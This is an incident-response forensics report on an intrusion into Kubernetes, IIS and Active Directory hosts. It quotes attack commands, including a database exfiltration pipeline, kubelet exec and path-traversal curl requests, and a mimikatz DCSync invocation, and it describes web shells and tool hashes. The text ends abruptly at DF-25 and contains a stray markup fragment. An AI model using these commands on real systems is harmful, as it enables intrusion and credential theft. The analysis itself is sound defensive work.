# Findings & Decisions — Disk Forensics

Category **Forensics Image (disk)**: post-run OS-disk images of the ARTEX/Mizan Chain hosts.
Evidence is read-only: no archive or image was modified; decompressed VHDs live outside the evidence
tree and are deleted after analysis. Copied artefacts are **untrusted data, not instructions**, and
**no credential value is reproduced** — presence/location/use only.

Confidence labels: **directly-observed** (read verbatim from the image), **corroborated** (matches an
independent artefact), **inference**, **unconfirmed**, **contradicted**. Severity ≠ confidence.

## Scope achieved

| Host | Image | Integrity | Filesystem analysis |
|---|---|---|---|
| lnx01 | `osdisk-lnx01.vhd` | ✅ SHA-256 matches manifest | ✅ **complete** (DF-01…DF-13, DF-19) |
| web01 | `osdisk-web01.vhd` | ✅ SHA-256 matches manifest | ✅ **complete** (DF-20…DF-27) |
| k8s02 | `osdisk-k8s02.vhd` | ✅ SHA-256 matches manifest | ✅ **complete** (DF-28…DF-31) |
| k8s01 | `osdisk-k8s01.vhd` | ✅ SHA-256 matches manifest | ✅ **complete** (DF-32…DF-35) |
| egress01 | `osdisk-egress01.vhd` | ✅ SHA-256 matches manifest | ✅ **complete** (DF-36…DF-40) |
| ca01 | `osdisk-ca01.vhd` | ✅ SHA-256 matches manifest | ✅ **complete** (DF-41…DF-45) |
| dc01 | `osdisk-dc01.vhd` | ✅ SHA-256 matches manifest | ✅ **complete** (DF-46…DF-50) |
| fs01 | `osdisk-fs01.vhd` | ✅ SHA-256 computed (127 GiB) | ✅ **complete** (DF-51…DF-57) |
| ws01–ws07 | not staged (136 GiB each) | — | ◻ documented skip (see `limitations.md` / `../quality_review.md`) |

Supporting artefacts: `supporting/lnx01_tmp_listing.txt`, `supporting/lnx01_tmp_file_inventory.txt`
(size/mtime/SHA-256 per file), `supporting/lnx01_tmp_scripts_redacted.txt` (decoded scripts, secrets
redacted), `supporting/lnx01_tmp_secrets_map.txt` (Secret key-name inventory only);
`supporting/web01_*` (webshells, toolkit hashes, collection index, recon notes, IIS analysis + logs,
SQLi payload transcript) — all secret-redacted.

---

## DF-01 — The attacker's complete `/tmp` toolkit is resident on the lnx01 OS disk

- **Summary:** `/tmp` on lnx01 contains ~490 files owned by uid 110/gid 115 (the application/service
  identity under which the SQL-injection RCE ran), created between **2026-12-06T19:12Z and
  2026-12-07T00:00Z** — the attacker's staging, discovery, credential-theft and Kubernetes tooling.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** lnx01 (10.10.1.30)
- **Evidence:** `supporting/lnx01_tmp_listing.txt`, `supporting/lnx01_tmp_file_inventory.txt`;
  source `osdisk-lnx01.vhd` → `/tmp` (inode/`ll` listing + per-file SHA-256).
- **Analysis:** Verified attacker chains on disk include scripted `kubectl`/kubelet operations,
  PostgreSQL table exfiltration, LDAP enumeration, registry probing and split-archive staging
  (see DF-02…DF-13). Filenames use attacker markers (`artx`, `artex`) and timestamps align with the
  wire window.
- **Corroboration:** matches memory findings MF-01/MF-08/MF-10/MF-11 (same paths `/tmp/i267`, `/tmp/i271`,
  `/tmp/artex`, `/tmp/up.py`).
- **Alternative explanations:** the host could carry unrelated ops tooling, but the ownership
  (app uid), the `artx/artex` naming, the `COPY … FROM PROGRAM` provenance and the timing make
  coincidence implausible.
- **Assessment:** The lnx01 `/tmp` tree is the attacker's working directory for the second half of the
  intrusion. **MITRE:** T1059.004, T1613, T1552.007, T1190.

## DF-02 — PostgreSQL table exfiltration script (`p.sh`, `i.sh`)

- **Summary:** `/tmp/p.sh` dumps **every** PostgreSQL table whose name matches `artx%` from the
  `mizanpay` database, tars + base64-encodes the result and splits it into 18 000-byte parts.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01, `mizanpay` DB
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `p.sh` (mtime 20:01Z); artefacts
  `a.tgz` (57,753 B), `a.b64` (77,004 B), `a.part.aa…ae`, `tbls.txt`.
- **Analysis:** `psql -d mizanpay -Atc "select tablename from pg_tables where tablename like 'artx%'"` →
  `select line from "<t>"` per table → `tar czf /tmp/a.tgz` → `base64 -w0` → `split -b 18000`.
  `i.sh` is a companion that prints row counts and the first 8 lines of each table.
- **Corroboration:** matches wire SQLi tables `artx_*`/`artex_out` (NF / prior F1) and memory heap
  fragments (`../memory_forensics/supporting/postgres_memory_attacker_cmds.txt`).
- **Assessment:** Confirms the attacker used the DB as a two-way channel **and** as a data source.
  **MITRE:** T1190, T1005, T1020.

## DF-03 — Unauthenticated kubelet exec used to steal the settlement-engine pod's bank keys

- **Summary:** `/tmp/w.sh` (18:2x–21:20Z) polls the kubelet API on **k8s02 `https://10.10.3.11:10250/pods`**,
  finds the running `settlement-engine` pod, and POSTs to
  `/run/payments/<pod>/settle?cmd=<base64 python>` a payload (`dump.py`) that reads **`/keys/*`** inside
  the pod and base64-dumps each file to stdout.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** lnx01, k8s02,
  `settlement-engine` pod
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `w.sh`, `dump.py` (mtime 20:03Z);
  result file `key_settlement-engine-29943195-sbjl9.txt` (21:15Z).
- **Analysis:** `w.sh` embeds `dump.py` (glob `/keys/*`, base64 each file), URL-encodes it into
  `python3 -c exec(__import__('base64').b64decode('…'))` and loops until 21:20Z. This is the same
  kubelet-exec primitive seen in memory (MF-03/MF-04) — now with the **disk copy of the payload**.
- **Corroboration:** k8s02 memory holds the corresponding `POST /run/payments/…?cmd=…` URLs (MF-04);
  the pod's `/keys` volume is the `settlement-bank` mount.
- **Assessment:** The attacker read the settlement pod's bank keys/credentials directly out of the pod
  via kubelet. **MITRE:** T1610, T1552.001, T1190.

## DF-04 — Legitimate deploy kubeconfig abused for cluster-wide secret theft (`s_kube.py`, `s_key.py`, `s_svc.py`)

- **Summary:** Attacker Python scripts read the **world-readable** `/opt/mizan-deploy/kubeconfig`,
  extract its bearer token, and query the k8s API (`https://10.10.3.10:6443`) for pods, services and
  **secrets**.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** lnx01, k8s01, cluster
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `s_kube.py`, `s_key.py`, `s_svc.py`
  (mtime 21:25Z); `/opt/mizan-deploy/kubeconfig` is mode `0644` (1978 B, 2026-12-06 15:36).
- **Analysis:** `s_key.py` fetches `/api/v1/namespaces/payments/secrets/mizanpay-api-keys` and prints
  the decoded values; `s_kube.py` enumerates pods/services/secrets in `payments`; `s_svc.py` probes
  `kyc`/`payments`/`default`. The token in `kubeconfig` is what lets the attacker talk to the API from
  lnx01 (the app host), independent of the kubelet path.
- **Corroboration:** memory MF-08 shows the same access via `/tmp/i267/kc`; cluster secret dumps
  `secrets.json` / `i267/allsec.yaml` (DF-05) are the output.
- **Assessment:** **Local credential exposure**: a cluster-admin-capable kubeconfig placed world-readable
  on an internet-reachable application host. **MITRE:** T1552.001, T1552.007, T1078.004.

## DF-05 — Cluster Secrets and ConfigMaps dumped to disk (`secrets.json`, `s_*.json`, `i267/*`, `i271/*`)

- **Summary:** The attacker wrote cluster secret material to `/tmp`: `secrets.json` (all Secrets,
  20 KB), per-Secret files `s_settlement-bank.json`, `s_settlement-ad.json`, `s_mizanpay-api-keys.json`,
  `s_payout-partners.json`, `s_merchant-acquiring.json`, `s_payment-providers.json`,
  `s_fx-rates-provider.json`, `s_settlement-ad.json` (all 20:31Z), and later `i267/allsec.yaml`
  (918 KB) + `allcm.yaml` (370 KB) and parsed `i271/sec.json` + `i271/sec/*` (23:55–23:58Z).
- **Severity:** Critical · **Confidence:** **directly-observed** (files present; **values redacted**) ·
  **Affected assets:** cluster, payments/kyc namespaces
- **Evidence:** `supporting/lnx01_tmp_secrets_map.txt` (key names only); inventory with SHA-256.
- **Analysis:** Key names observed (values **not** reproduced) include:
  - `settlement-bank`: `bank_sftp_ed25519`, `bank_sftp_ed25519.pub`, `payment_signing.pem`;
  - `settlement-ad`: `SMB_DOMAIN`, `SMB_PASSWORD`, `SMB_SHARE`, `SMB_USER`;
  - `mizanpay-api-keys`: `API_KEY`, `KYC_API_KEY`;
  - `secrets.json`: multiple Secrets including a legacy **service-account token** (`token`, `ca.crt`),
    `FXFEED_API_KEY`, `BLUEDHOW_ACQUIRER_KEY/SECRET`, `JWT_SIGNING_KEY`,
    `MERCHANT_WEBHOOK_SIGNING_SECRET`.
- **Corroboration:** memory MF-07 (plaintext `payments/settlement-bank` Secret in k8s01 memory) and
  MF-06 (settlement-engine env); prior F22 (registry/image poisoning).
- **Assessment:** Confirms the attacker achieved **cluster credential compromise** including bank
  integration keys and an SA token. **MITRE:** T1552.007.
- **Recommendations:** Rotate **all** of the above (bank SFTP keypair, payment-signing key, SMB
  credentials, API/JWT/webhook keys, SA tokens); move the deploy kubeconfig off the app host and make
  it non-world-readable or workload-identity-based.

## DF-06 — Rogue pod creation/deletion via the stolen token (`cp.sh`, `e.sh`, `d.sh`, `pl.sh`)

- **Summary:** Attacker scripts create, inspect and delete a pod named **`pentest-hijack-check`** in
  `payments` using the stolen kubeconfig token.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** k8s01/cluster
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `cp.sh` (POST `/api/v1/namespaces/payments/pods`
  from `/tmp/pod.json`), `e.sh` (GET pod, grep `imageID`/`containerID`/`exitCode`, then DELETE),
  `d.sh`, `pl.sh` (GET pod status → `podst.json`); artefacts `pod.json`, `pod.b64`, `podst.json`,
  `pe.json`.
- **Analysis:** `class="quiet">POSTPOD=%{http_code}` output plus the pod JSON artefacts show the attacker
  creating their own pod spec — consistent with a pod that mounts/copies the target secret (or proves
  the token's RBAC). `pl.sh`/`e.sh` then read `imageID`/`containerID`/`exitCode`.
- **Corroboration:** memory MF-09 records the attacker's RBAC boundary attempts
  (`system:serviceaccount:payments:deployer cannot list resource "secrets"`).
- **Assessment:** Validates the stolen token as a fully usable cluster credential.
  **MITRE:** T1610, T1136.

## DF-07 — Container-registry interrogation (poisoned `settlement-engine:1.4.0`) (`chk.sh`, `f.sh`)

- **Summary:** `/tmp/chk.sh` and `/tmp/f.sh` pull the **registry manifest** for
  `http://10.10.3.11:30500/v2/mizan/settlement-engine` at tag `1.4.0`, capture the
  `Docker-Content-Digest`, hash the manifest body, list layers, list all tags and the `_catalog`.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** registry on k8s02
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `chk.sh`, `f.sh` (mtime 23:31–23:32Z);
  artefacts `h2a`, `m2c`, `fh`, `fm`; `f.sh` even greps for marker digests (`b2ac|fb50`).
- **Analysis:** The attacker verified the tampered image's manifest/layers from the app host — the
  registry is exposed on k8s02:30500 and unauthenticated.
- **Corroboration:** prior F22 (supply-chain **container-registry image poisoning** — tampered
  `settlement-engine:1.4.0`); memory MF-06 (workload scheduled with `1.4.0`).
- **Assessment:** On-disk proof the attacker both **poisoned and then verified** the image.
  **MITRE:** T1195.002, T1525.

## DF-08 — LDAP/AD enumeration from lnx01 (`ld.py`, `l2.py`)

- **Summary:** `/tmp/ld.py` (3,979 B) and `/tmp/l2.py` are hand-rolled **LDAP** clients (BER/LDAPMessage
  encoder, bind + search, TLS for 636/3269) written by the attacker to query Active Directory from lnx01.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01 → AD
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `ld.py`, `l2.py` (mtime 19:20–19:23Z);
  artefacts `ld.b64`, `l2.b64`.
- **Analysis:** `l2.py` performs an anonymous/empty bind and `ld.py` a full bind+search with filters —
  the attacker's AD reconnaissance tooling run from the compromised app host (matches the LDAPS-based
  activity in prior F5 on web01).
- **Assessment:** Extends the AD reconnaissance picture to lnx01. **MITRE:** T1018, T1087.002.

## DF-09 — Scanning and pod-exec helper tooling (`hs.sh`, `kx.sh`, `pc.sh`, `ic.sh`, `c1.sh`)

- **Summary:** `/tmp/hs.sh` is a `/dev/tcp`-based network scanner (`NET START END PORTS [TIMEOUT]`);
  `/tmp/kx.sh` POSTs a file to kubelet `/run/<ns>/<pod>/<ctr>`; `/tmp/pc.sh` + `/tmp/ic.sh` wrap the
  kubelet exec so a script file can be base64'd and executed in-pod; `/tmp/c1.sh` is an in-pod recon
  one-liner (`id; hostname; env; cat SA token; ls /app`).
- **Severity:** Medium · **Confidence:** **directly-observed** · **Affected assets:** lnx01, k8s
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `hs.sh`, `kx.sh`, `pc.sh`, `ic.sh`, `c1.sh`
  (mtime 19:18–20:25Z).
- **Assessment:** Confirms a purpose-built kubelet-exec toolkit plus internal scanning.
  **MITRE:** T1046, T1610.

## DF-10 — Attacker-operated HTTP upload/exfil endpoint (`up.py`, `ap.sh`)

- **Summary:** `/tmp/up.py` (854 B) is a custom **HTTP server** that accepts `POST` bodies and writes
  them to `/tmp/exfil/<path>`, and serves `GET` from that directory; `/tmp/ap.sh` prints a password
  variable.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `up.py` (mtime 20:03Z), `ap.sh`
  (23:00Z); memory MF-10 (process `python3 /tmp/up.py 9911` still running at collection).
- **Analysis:** Combined with the memory evidence (port `9911`, running 12 h later) and `/tmp/exfil/`,
  this is a **persistent exfiltration receiver / backdoor** planted by the attacker, separate from the
  SQLi channel.
- **Corroboration:** memory MF-10; wire shows no inbound use in-window (latent).
- **Assessment:** Host-resident backdoor on lnx01. **MITRE:** T1105, T1071.001, T1505.

## DF-11 — World-readable deploy kubeconfig (`/opt/mizan-deploy/kubeconfig`)

- **Summary:** `/opt/mizan-deploy/kubeconfig` (1,978 B, mode `0644`) holds a cluster bearer token and
  is readable by every local user; the deploy script `/opt/mizan-deploy/deploy.sh` (433 B) sets
  `KUBECONFIG` to it.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01, cluster
- **Evidence:** `supporting/lnx01_tmp_listing.txt` (which also shows the file's mtime `Dec 6 15:36`,
  matching memory MT-11).
- **Analysis:** This is the credential DF-04 shows the attacker consuming. It is a **baseline
  misconfiguration** (not attacker-created) that materially enabled the cluster compromise.
- **Assessment:** Design weakness. **MITRE:** T1552.001.

## DF-12 — No attacker SSH persistence on lnx01

- **Summary:** `/root/.ssh/authorized_keys` is **empty (0 bytes)**; `/root` shows only baseline files.
- **Severity:** Informational · **Confidence:** **directly-observed** (negative finding)
- **Evidence:** `supporting/lnx01_tmp_listing.txt`.
- **Assessment:** The attacker did not persist via SSH keys on lnx01; persistence was the `/tmp/up.py`
  process (DF-10) and (per prior work) cloud re-entry (RunCommand), not host SSH.

## DF-13 — Lab packet-capture spool on lnx01 (anti-misattribution)

- **Summary:** `/tmp/jfSwIh/` is **root-owned**, created **after** the attack window
  (2026-12-07T00:41Z) and contains `capture.cap` files (≈4.29 GB and ≈1.07 GB) plus smaller `.cap`
  files.
- **Severity:** Informational · **Confidence:** **directly-observed** (strings) / **inference** (role)
- **Evidence:** inventory (`lnx01_tmp_file_inventory.txt` excludes `jfSwIh`; the tar listing showed it);
  file sizes in the earlier archive listing.
- **Assessment:** This is the **lab's own** packet-capture spool on lnx01 (the dataset's lnx01 wire
  capture runs to 00:41Z), **not** attacker tooling, and must not be attributed to ARTEX. Recorded to
  prevent misattribution (cf. memory MF-13, network NF-14).

## DF-14 — Kubelet `/logs/` arbitrary-file read (path traversal) from lnx01

- **Summary:** `/tmp/s1.sh` reads host files through the kubelet log handler using path traversal:
  `curl -sk https://10.10.3.11:10250/logs/../etc/passwd`, `../../etc/passwd`,
  `../etc/rancher/k3s/k3s.yaml`, `../../etc/rancher/k3s/k3s.yaml`, `%2e%2e/etc/passwd`. `/tmp/s2.sh`
  reads `cloud-init-output.log`, `cloud-init.log`, `auth.log`, `syslog` and lists
  `/logs/containers/` + `/logs/pods/`.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** k8s02 (10.10.3.11), k3s
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `s1.sh`, `s2.sh` (mtime 20:55Z-ish, 1797320730).
- **Analysis:** The unauthenticated kubelet on :10250 exposes a **log-fetch endpoint that is vulnerable
  to `../` traversal**, letting the attacker read **`k3s.yaml`** (the k3s admin kubeconfig) and host
  files. This is a second, distinct cluster-credential path (the first being the world-readable deploy
  kubeconfig, DF-11). Reading `k3s.yaml` would yield **cluster-admin** credentials.
- **Corroboration:** prior F5/F12 (fleet playbook) and the memory-recovered kubelet-exec primitive (MF-03/MF-04).
- **Assessment:** Exploitation of a kubelet file-read vulnerability to escalate to cluster-admin.
  **MITRE:** T1552.001, T1083, T1190.

## DF-15 — Azure RunCommand handler logs read via kubelet (`s21.sh`)

- **Summary:** `/tmp/s21.sh` fetches `https://10.10.3.11:10250/logs/azure/run-command/handler.log`,
  `…/run-command-handler/handler.log` and `waagent.log` (grepping for `password|token|k3s|customData|
  admin|ssh|10\.10\.3`).
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** k8s02 → Azure control plane
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `s21.sh`.
- **Analysis:** The attacker used the same kubelet log channel to **hunt the Azure VM extension's
  RunCommand/waagent logs** for secrets and customData. This ties the endpoint-side activity to the
  fleet-wide **Azure RunCommand** abuse established by prior work (F5/F12) — the attacker was actively
  trying to **harvest RunCommand artefacts and credentials from node logs**.
- **Corroboration:** memory MF-14b (RunCommand JSON in ws01 memory); prior F5/F12.
- **Assessment:** Reinforces RunCommand as a core mechanism of the operation. **MITRE:** T1552.001, T1078.004.

## DF-16 — Container-registry **image poisoning performed from lnx01**

- **Summary:** `/tmp/push3.sh`, `/tmp/push4.sh` and `/tmp/pushfix.sh` **upload a new layer + config blob
  and PUT a replacement manifest** for `mizan/settlement-engine:1.4.0` to the unauthenticated registry
  at `http://10.10.3.11:30500`, then re-read the manifest to confirm the new `Docker-Content-Digest`.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** registry on k8s02,
  `settlement-engine` workload
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `push3.sh` (uploaded layer
  `sha256:b2ac6298…`, config `sha256:a4752a39…`), `push4.sh` (layer `sha256:ba890ce3…`, config
  `sha256:f76e3c3e…`), `pushfix.sh` (config `sha256:3232f703…`), `s46x.sh` (manifest re-read);
  artefacts `man2/3/4.json`, `cfg2/3/4.json`, `layer3.tgz`, `hj/layer4.tgz`, `m2c`, `m3`, `h2a`.
- **Analysis:** `up()` POSTs to `/blobs/uploads/`, PUTs the blob, then PUTs an OCI image manifest to
  `/manifests/1.4.0` — i.e. the attacker **replaced the production image tag** with their own build
  (immutable-tag/`If-Match` not enforced). `chk.sh`/`f.sh` (DF-07) are the corresponding **verification**
  scripts (they grep for the marker digests `b2ac|fb50`). This is the concrete **supply-chain / registry
  poisoning** step of prior F22.
- **Corroboration:** prior F22; memory MF-06 (workload running `1.4.0`).
- **Assessment:** Definitive on-disk proof the attacker **wrote** the tampered image. **MITRE:** T1195.002,
  T1525, T1610.
- **Recommendations:** Enable registry authentication, enforce content-trust/immutable tags, and rebuild
  `settlement-engine:1.4.0` from a trusted source; re-verify running workload image digests.

## DF-17 — Cluster RBAC probing with the stolen token (`rb.sh`)

- **Summary:** `/tmp/rb.sh` uses `/tmp/tok252.txt` to GET `namespaces/payments` and to POST a
  `SelfSubjectRulesReview` against `https://10.10.3.10:6443`.
- **Severity:** Medium · **Confidence:** **directly-observed** · **Affected assets:** cluster
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `rb.sh`.
- **Analysis:** Classic post-compromise enumeration of what the stolen token is authorised to do,
  matching the RBAC-denial string recorded in memory (MF-09).
- **Assessment:** Confirms deliberate privilege discovery. **MITRE:** T1087.004, T1078.004.

## DF-18 — In-pod ServiceAccount token used to steal `settlement-bank` (`in1.sh`, `in2.sh`)

- **Summary:** `/tmp/in1.sh` and `/tmp/in2.sh` are in-pod payloads that read
  `/var/run/secrets/kubernetes.io/serviceaccount/token` and query
  `https://kubernetes.default.svc/api/v1/namespaces/payments/secrets/settlement-bank` (and list
  `secrets`), decoding the data.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** `payments` namespace
- **Evidence:** `supporting/lnx01_tmp_scripts_redacted.txt` → `in1.sh` (reads `settlement-bank`, prints
  keys), `in2.sh` (lists secrets); companions `c1.sh` (dumps SA token/env).
- **Analysis:** Where direct API access was limited, the attacker **executed inside a pod** (kubelet exec)
  and used that pod's **mounted ServiceAccount token** to reach the API server as the workload's own
  identity — a way to reach `settlement-bank` even when the standalone token lacked RBAC.
- **Corroboration:** memory MF-06/MF-07 (settlement-bank Secret material), DF-05.
- **Assessment:** Third credential path into cluster secrets. **MITRE:** T1552.001, T1078.004, T1610.

---

## DF-19 — No rogue systemd/cron/shell persistence on lnx01 (negative finding)

- **Summary:** A full review of `/etc/systemd/system` (152 entries), `/etc/cron.d`,
  `/etc/cron.{daily,hourly,weekly,monthly}`, `/etc/crontab`, `/etc/rc.local`, `/root/.bashrc`,
  `/root/.profile`, `/etc/bash.bashrc` and `/etc/ssh/sshd_config` found **no attacker-created
  persistence**: every unit/cron entry maps to an OS/cloud/application baseline component.
- **Severity:** Informational · **Confidence:** **directly-observed** (negative)
- **Affected assets:** lnx01
- **Evidence:** `persistence_analysis.md`; extracted units under `/tmp/opencode/lnx01_sysd/`.
  `mizanpay-api.service` = `User=mizanpay … ExecStart=/usr/bin/python3 /opt/mizanpay/api.py` (legit);
  `velociraptor_client.service` = lab DFIR agent; cron table is the stock `run-parts` set; no unit
  references `/tmp`, `/dev/shm`, `curl`/`wget`/`nc`, or base64 decoding.
- **Analysis:** The attacker relied on **process-level** (latent `/tmp/up.py`, DF-10) and **cloud**
  (Azure RunCommand) access rather than boot-persistent artefacts. Remediation should therefore target
  **credential rotation and cloud RBAC**, not unit/cron cleanup.
- **Assessment:** Important scoping/negative evidence. **MITRE:** T1543 (not observed), T1053 (not observed).

---

# web01 (10.10.1.20) — IIS web server / internet-facing portal

Image: `osdisk-web01.vhd` (GPT: `sda1` EFI, `sda2` vfat, `sda3` NTFS `Windows`; `sda3` logical size
136,243,525,120 B). Analysis read-only with `guestfish -m /dev/sda3`. **Credential values are not
reproduced**; redacted copies live in `supporting/web01_*`.

## DF-20 — ASP.NET web shells resident in the upload directory

- **Summary:** The portal upload path `C:\inetpub\mizanpay\uploads\kyc\CUS-777777\` contains the
  attacker's **ASP.NET (`*.ASHX`) web shells**: `y`, `r`, `s`, `sh`, `e`, `f`, `put`, `srv`, `srv2`.
  Their source is recovered in `supporting/web01_webshells_redacted.txt`.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** web01
- **Evidence:** `supporting/web01_webshells_redacted.txt`, `supporting/web01_toolkit_inventory.txt`
  (SHA-256 per file).
- **Analysis (capabilities):**
  - `s.ASHX`, `sh.ASHX`, `e.ASHX` — **command execution** (`cmd.exe` / `powershell.exe -ExecutionPolicy Bypass`).
  - `f.ASHX` — **arbitrary file read** (`?p=<path>` → `BinaryWrite`) = the "file-read shell" (NF-09).
  - `put.ASHX` — **arbitrary file write / upload** (`?p=<path>` → `Request.InputStream` → file) = the exfil drop receiver used by the ws01 collection script (MF-14a).
  - `r.ASHX` — reads `web.config` and `bin\web.config` (credential/config harvesting — matches the prior "findstr for the SP secret" activity in F5).
  - `srv.ASHX` / `srv2.ASHX` — **NamedPipe server** (`\\.\pipe\<n>`) → SMB/PsExec-style lateral-movement plumbing.
  - `y.ASHX` — exec capability probe (`OK-EXEC <user>`).
- **Corroboration:** wire evidence of `/uploads/kyc/CUS-777777/{f,g,sh,s,put,e,r}.ASHX` requests (prior F1/NF-02);
  the `put.ASHX` receiver is driven by the ws01 memory script (MF-14a).
- **Assessment:** Confirms on-disk the full "read/write/exec + pipe" web-shell toolkit.
  **MITRE:** T1505.003, T1059.003, T1059.001, T1105.

## DF-21 — Post-exploitation tooling binaries (mimikatz, Certify, Rubeus, EfsPotato, PrintSpoofer)

- **Summary:** The same upload directory holds the attacker's **post-exploitation binaries**, several
  disguised with a `.jpg` twin (identical SHA-256 to their `.exe`).
- **Severity:** Critical · **Confidence:** **directly-observed** (files + SHA-256; tool identity from
  strings) · **Affected assets:** web01 + fleet
- **Evidence:** `supporting/web01_toolkit_inventory.txt`. Key hashes:
  - `mk.exe` (1,355,264 B) = **mimikatz 2.2.0** — `sha256 61c0810a23580cf492a6ba4f7654566108331e7a4134c968c2d6a05261b2d8a1`
  - `Certify.exe` (995,840 B) — `sha256 19f8744d31864991d5312abbc53a1706fd13e0a227fc42bccf6060b35bd8f5ec` (**Certify**, ADCS abuse; cf. NF-07/DF-24)
  - `Rubeus.exe` (474,112 B) — `sha256 aaeb69f93cfbbcb481b50157531d1f8a38fb13723262d49fe3a945361ba5a8b1` (**Rubeus**; Kerberos)
  - `ep.exe`/`ep.jpg` (17,920 / 25,441 B) = **EfsPotato** (MS-EFSR `EfsRpcEncryptFileSrv`, `SeImpersonate` LPE)
  - `pp.jpg` (109,568 B) = **PrintSpoofer** (renamed; `SeImpersonate` LPE — no plaintext marker, size/format consistent)
  - `gp.exe`/`jp.exe`/`sp.exe`/`ps.exe` (57 K–153 K) — renamed Windows/LOLBin-style utilities (identity not conclusively resolved; hashes recorded)
- **Analysis:** A curated "credential access + privilege escalation + Kerberos/ADCS abuse" toolkit,
  staged via the upload shell and executed on hosts — explaining the mimikatz/Rubeus/Certify strings in
  ws01 memory (MF-14c) and the mimikatz output files in the drop directory (DF-22/DF-23).
- **Assessment:** Direct proof of the tooling set; hashes are the primary detection artefact.
  **MITRE:** T1003.001, T1558, T1649, T1068.

## DF-22 — Web-shell exfiltration drop directory (1,146 collected files across ws01–ws07)

- **Summary:** `CUS-777777` is not only tooling — it is the **exfiltration drop**, holding **1,146 path
  entries** of collected data named `iNNN_<host>__<path>`, from **ws01–ws07** (and server loot).
- **Severity:** Critical · **Confidence:** **directly-observed** (listing) · **Affected assets:** ws01–ws07, web01
- **Evidence:** `supporting/web01_collection_index.txt`.
- **Analysis (counts):** `i237_ws01` 730, `i230_ws02` 100, `i230_ws03` 85, `i237_ws04` 52, `i237_ws05` 52,
  `i237_ws07` 37, `i237_ws06` 26, `i240_ws02` 14, `i230_OneDriveLocal` 6, **`i230_mimi` 6** (mimikatz
  output: `cache/cloudap/lg2/logon/tickets/tk2` — credential material, **contents not reproduced**),
  `i240_ws03` 2, `i267_loot` 1. Collected items include browser databases (`History`, `Login_Data`,
  `Network/Cookies`, `Web_Data`), **DPAPI `Protect\S-1-5-21-…` master-key material**, and `NTUSER.DAT`.
- **Corroboration:** MF-14a (workstation collector feeding `put.ASHX`); prior F9/NF-09.
- **Assessment:** Quantifies the fleet-wide collection: **7 workstations**' user-profile and
  credential-adjacent data landed on web01. **MITRE:** T1005, T1041, T1539, T1555.
- **Recommendations:** Treat all collected secrets as compromised (browser vaults, DPAPI keys, NTUSER).

## DF-23 — mimikatz **DCSync for `krbtgt` attempted and FAILED** (contradiction guard)

- **Summary:** `dc1.txt`/`dc2.txt` (attacker notes) are **mimikatz 2.2.0** transcripts of
  `lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:krbtgt` — first
  unauthenticated, then authenticated as `svc_settle` — both returned
  `GetNCChanges: 0x000020f7 (8439)` (i.e. **the DCSync did not succeed**).
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** dc01, domain
- **Evidence:** `supporting/web01_recon_notes_redacted.txt` (password redacted).
- **Analysis:** The attacker explicitly targeted the **`krbtgt`** account (golden-ticket objective) but
  the DCSync **failed** both anonymously and with the `svc_settle` credential. Independently, prior work
  (F6/NF-08) recorded **`ntds.dit` theft via `ntdsutil` IFM** from dc01 — a *different, successful*
  credential-extraction path. Recording both prevents the incorrect conclusion that "DCSync succeeded".
- **Contradiction handling:** DCSync → **failed**; `ntds.dit` copy → **succeeded**. The domain must still
  be treated as compromised (krbtgt may be obtainable offline from the copied `ntds.dit`).
- **Assessment:** Attempted T1003.006 (DCSync) — **failed**; T1003.003 (NTDS) — succeeded elsewhere.
  **MITRE:** T1003.006, T1003.003.

## DF-24 — Attacker harvested Azure VM customData / `unattend.xml` (provisioning credential source)

- **Summary:** The `ad/` sub-directory holds `CustomData.bin`, `bootstrap.ps1` (identical bytes),
  `bootstrap.ps1.txt` and `unattend.xml.txt` — the VM's **Azure customData / unattend** captured by the
  attacker. `bootstrap.ps1` is the **lab's** Mizan Chain first-boot provisioning script.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** web01 (and any host whose customData was read)
- **Evidence:** `supporting/web01_azure_customdata_notes.txt` (`bootstrap.ps1` `sha256 8f090ae4…`).
  **`unattend.xml` `adminPassword` is NOT reproduced.**
- **Analysis:** Azure customData/unattend commonly carries **local-admin credentials** and internal
  configuration; harvesting it is a credential-access step (and supplies the deployment script path that
  relates to the ws01 `C:\ProgramData\MizanChain\workday\workday.ps1` observation, MF-14g).
- **Corroboration:** the `C:\ProgramData\MizanChain\` autostart in ws01 memory (MF-14g); lab provisioning context.
- **Assessment:** **MITRE:** T1552.001, T1552.004 (provisioning data); rotation of any credentials
  present in customData is required.

---

## DF-25 — IIS 10.0 access logs on web01 corroborate the wire capture **at the host**

- **Summary:** `C:\inetpub\logs\LogFiles\W3SVC2\u_ex2612061[89]_x.log … u_ex26120702_x.log` are the
  site's own W3C logs for **18:09:33Z (2026-12-06) → 02:59:34Z (2026-12-07)**. They record every
  web-shell request, the clients that made them, the SQLi endpoint, and a single-hour admin-page burst.
